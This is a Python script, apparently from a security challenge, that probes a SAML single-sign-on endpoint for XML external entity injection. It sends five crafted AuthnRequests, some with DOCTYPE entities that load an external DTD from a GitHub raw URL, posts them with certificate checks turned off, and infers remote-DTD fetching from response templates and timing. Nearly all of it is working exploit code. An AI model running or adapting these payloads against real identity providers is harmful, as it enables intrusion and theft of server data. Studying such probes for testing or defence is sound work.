"""XXE probe for /idp/SSO.saml2 (CVE-2021-41770 candidate).

Four AuthnRequests differing only in how the Issuer value is produced:
  a) literal PF-DEMO (baseline)
  b) literal UNKNOWN-SP (unknown-partner baseline)
  c) internal DTD entity -> PF-DEMO (DOCTYPE acceptance)
  d) external DTD on raw.githubusercontent.com -> PF-DEMO (remote fetch)

Distinct response status/template/timing for (c) vs parse-error, and (d)
matching (c), indicates the parser processes DOCTYPE and fetches remote DTDs.
"""

import base64
import http.client
import re
import ssl
import time
import urllib.parse

RAW = "https://raw.githubusercontent.com/mmqbfr/pf-referents/main/xxe.dtd"

HEAD = ('<samlp:AuthnRequest xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" '
        'xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" '
        'Version="2.0" ID="Abc123" IssueInstant="2026-01-01T00:00:00Z" '
        'Destination="https://localhost:9031/idp/SSO.saml2">')


def request(doctype, issuer):
    return (doctype + HEAD + f"<saml:Issuer>{issuer}</saml:Issuer>"
            "</samlp:AuthnRequest>")


CASES = [
    ("a-plain-pfdemo", "", "PF-DEMO"),
    ("b-plain-unknown", "", "UNKNOWN-SP"),
    ("c-internal-dtd",
     '<!DOCTYPE samlp:AuthnRequest [<!ENTITY x "PF-DEMO">]>', "&x;"),
    ("d-external-dtd",
     f'<!DOCTYPE samlp:AuthnRequest [<!ENTITY % d SYSTEM "{RAW}">%d;]>', "&x;"),
    ("e-external-dtd-unknown",
     f'<!DOCTYPE samlp:AuthnRequest [<!ENTITY % d SYSTEM "{RAW}">%d;]>',
     "&y;"),
]


def post(xml):
    body = urllib.parse.urlencode(
        {"SAMLRequest": base64.b64encode(xml.encode()).decode()})
    c = http.client.HTTPSConnection("ex1.califchallenge.com", 9031,
                                    context=ssl._create_unverified_context(),
                                    timeout=60)
    t0 = time.time()
    c.request("POST", "/idp/SSO.saml2", body,
              {"Content-Type": "application/x-www-form-urlencoded"})
    r = c.getresponse()
    page = r.read().decode(errors="replace")
    dt = time.time() - t0
    c.close()
    template = "unknown"
    for t in ("sp.sso.error.page", "general.error.page", "idp.sso.error.page",
              "sso.error.page", "idp.error.page"):
        if "template name: " + t in page:
            template = t
            break
    ref = re.search(r"Reference#:\s*([0-9-]+)", page)
    return r.status, template, (ref.group(1) if ref else "-"), dt


for name, doctype, issuer in CASES:
    status, template, ref, dt = post(request(doctype, issuer))
    print(f"{name}: HTTP {status} template={template} ref={ref} {dt:.2f}s")
